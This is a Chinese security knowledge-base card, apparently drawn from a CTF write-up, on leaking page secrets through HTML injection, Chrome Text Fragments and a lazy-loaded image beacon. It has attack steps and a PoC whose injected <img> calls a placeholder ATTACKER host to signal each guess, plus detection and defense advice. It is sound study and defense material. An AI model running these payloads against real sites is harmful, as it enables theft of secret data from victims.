---
id: web-generic-xs-leaks-text-fragments-lazy-image-scroll-leak
title: 'Text Fragments 匹配 + 懒加载图片滚动外带：HTML 注入下用 #:~:text 二分爆破页面内 flag（lettering 逐字符分块，需 user activation）'
type: scenario
domain: web
path: web/generic/xs-leaks
technique: text-fragments-scroll-lazy-image-exfil
tags:
- web
- xs-leaks
- text-fragments
- lazy-loading
- user-activation
- html-injection
- chrome
- exfiltration
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V932
  verified_at: '2026-11-17T23:01:59+08:00'
  notes: 已对照原文全文及7张图片核对：#:~:text 多指令二分、同标签单词匹配限制、lettering 逐字符拆分、<br> 推出视窗+loading=lazy 图片回连、Chrome 80+ 与 user activation/uBlock 保持激活的版本边界均与原文一致（图07 确认 uBlock Origin 1.26.0、flag 格式）。dedup 仅 related（CSS 外带等其它 XS-Leaks 卡），非同一条链；dup-scan 无涉及 pair。confidence medium 合理。未实机复跑。
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-text-fragments-lazy-image-scroll-leak/
draft: false
kb_aliases:
- 文本片段侧信道
- ScrollToTextFragment 外带
- '#:~:text 爆破'
- 懒加载图片 oracle
- lettering 逐字符拆分
---

## 一句话结论

当攻击者能在含敏感文本的页面做 HTML 注入时，可利用 Chrome 的 Text Fragments（`#:~:text=`）：把猜测的字符组合写成多个 text 指令拼进 URL，只有命中页面文本时浏览器才会滚动到该处；先注入大量 `<br>` 把 flag 挤出视窗、再放一个 `loading=lazy` 的图片，命中导致滚动、图片进入视窗才向攻击者发起请求——回连与否即一位布尔值，用二分法即可逐位还原 flag。

## 原理

- **Text Fragments 是浏览器内建的“URL 指定文本高亮”**：`https://host/page#:~:text=[prefix-,]textStart[,textEnd][,-suffix]` 会让页面滚动到匹配文本并高亮；`prefix`/`suffix` 仅作上下文约束，`textStart`/`textEnd` 之间是真正匹配的区间。
- **匹配粒度限制**：只能匹配同一块（同一标签）内的完整单词，不能匹配单词中间的部分，也不能跨标签匹配；因此直接 `text=P,C,T,-F` 匹配单字符 flag 往往失败。
- **lettering 把文本拆成逐字符块**：目标站加载了 jQuery + Lettering.js 并调用 `$("em").lettering()`，会把 `<em>` 内容拆成 `<span class="char1">P</span><span class="char2">C</span>...`；攻击者通过 HTML 注入插入 `<em>` 时，flag 文本被拆成单字符块，Text Fragments 就能按字符边界组合出 `text=T-,F,{,-X` 这类前缀/起点/终点/后缀指令来测试候选串。
- **命中转为可观测请求（懒加载）**：注入几十个 `<br>` 把 flag 推到视窗之外，并在其后插入 `<div><img src="http://attacker/exfiltrated" loading="lazy"></div>`；图片位于视窗外默认不加载，Text Fragment 命中触发滚动使图片进入视窗，浏览器才发起请求。回连 = 命中，无回连 = 未命中。
- **可批量与二分**：一个 URL 可带多个 `&text=` 指令，页面只要命中其中任意一个就会滚动；把候选字符集分成两半，各生成一批 text 指令，按是否回连判断命中落在哪一半，逐轮二分到单字符，再追加前缀继续下一位。
- **User Activation 前提**：Chrome 规定 Text Fragment 指令只在“由用户激活触发的完整导航”中生效，防止被反复利用任意读取页面；原文场景中管理员点击攻击者链接提供激活状态，题目环境还装有 uBlock Origin，其扩展框架的 postMessage 会复制/保持激活状态，使后续导航仍可使用 text fragment。
- **成立条件**：目标浏览器支持 Text Fragments（Chrome 80+）且攻击能促成带用户激活的完整导航；页面存在可注入 HTML 的入口并能加载外部图片（`img-src` 允许）；敏感文本可由注入的 `<em>`/lettering 拆分为字符块。

## 触发条件

- HTML 注入点（可插入任意标签与属性，且不受 CSP 阻止外部图片加载）。
- 敏感文本在页面中可被样式化/拆分为逐字符块（页面自身引入 lettering.js 或等价逐字拆分）。
- 受害者使用支持 Text Fragments 的 Chromium，且攻击者可诱导其点击链接产生 user activation（或环境中存在保持激活的扩展）。
- 攻击者可架设记录 GET 请求的服务器，并能在一次爆破中构造多个 text 指令的 URL。

## 利用步骤

1. 找到可注入 HTML 的入口（原文为 issue 的 image URL 与登录失败回显 username），确认可以插入 `<br>`、`<em>`、`<img loading=lazy>` 等标签。
2. 在含 flag 的页面注入 `足够多的 <br>` 把 flag 及后面的懒加载图片推出视窗；注入 `<div><img src="http://attacker/exfiltrated" loading="lazy"></div>` 作为命中探测器。
3. 构造候选 URL：`http://target/page#:~:text=<前缀>-,<首字符>,<次字符>,-<后缀>`，并把候选字符集拆成多组，每组写成 `&text=` 指令。
4. 诱导管理员以带注入内容的会话打开/跳转到该 URL（需 user activation；可通过 meta refresh 链、session 注入等把注入内容带到 flag 页面）。
5. 观察攻击者服务器是否收到 `/exfiltrated`：命中则该组包含正确下一字符，继续二分该组；未命中换另一组。确定字符后追加到前缀，重复下一位。
6. 最终拼接出完整 flag；也可用属性选择器/滚动条等其它 oracle 替代懒加载图片。

## PoC

命中探测器（注入到 flag 页面的 HTML）：

```html
<br><br><br><br><br><br>...<br>
<div align="left"><img src="http://ATTACKER/exfiltrated" loading="lazy"></div>
<em>FLAG_PLACEHOLDER</em>
```

带 Text Fragments 的 URL（候选字符集 = 0-9A-Z_ 的一部分，命中任意一个即滚动）：

```http
GET /issue.php?id=3#:~:text=T-,F,{,-0&text=T-,F,{,-1&text=T-,F,{,-2&text=T-,F,{,-3&text=T-,F,{,-4&text=T-,F,{,-5&text=T-,F,{,-6&text=T-,F,{,-7&text=T-,F,{,-8&text=T-,F,{,-9 HTTP/1.1
Host: target
```

攻击者服务器只需记录 `GET /exfiltrated` 是否存在，即完成一次二分判定。

## 变体与关联

- 变体：不用懒加载图片，可用“命中滚动后元素获得焦点/触发 `:target` 样式加载背景图”等方式回连；也可用帧计数、滚动条背景 URL 作为 oracle。
- 变体：`text=` 指令同时保留前缀/后缀上下文，可减少跨位置误匹配；flag 字符集含 `{}` 等特殊字符时需 URL 编码。
- 关联：CSS 连字滚动条外带见 [[web-generic-xs-leaks-css-ligature-font-scrollbar-exfil]]；帧计数与状态码 oracle 见 [[web-generic-xs-leaks-window-length-frame-counting]]、[[web-generic-xs-leaks-script-onload-status-code-oracle]]；XSS 外带多通道见 [[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]。
- 边界：Text Fragments 需要用户激活与完整导航，SPA/无激活的自动跳转会失效；uBlock 复制激活的行为与版本有关，未安装扩展的环境可能需其它方式保持激活；跨标签/拆分文本无法匹配；Chrome 对 fragment 指令数量与长度也有限制。

## 检测与防御

- 检测：URL 中出现 `#:~:text=` 且同一参数重复多个 `text=` 指令、频繁变化的字符组合；页面被大量 `<br>` + `loading=lazy` 外部图片注入；短时间内从同一客户端发起大量带不同 fragment 的请求。
- 防御：对用户输入做 HTML 上下文编码，禁止注入标签；CSP `img-src` 白名单化；敏感文本不要渲染在可被注入内容同页的 DOM 中；对登录失败回显、图片 URL 等注入点做严格校验。
- 加固：关注 Text Fragments 相关浏览器安全策略更新（user activation 限制），升级浏览器；服务端对异常高频 fragment 请求做限速与告警。
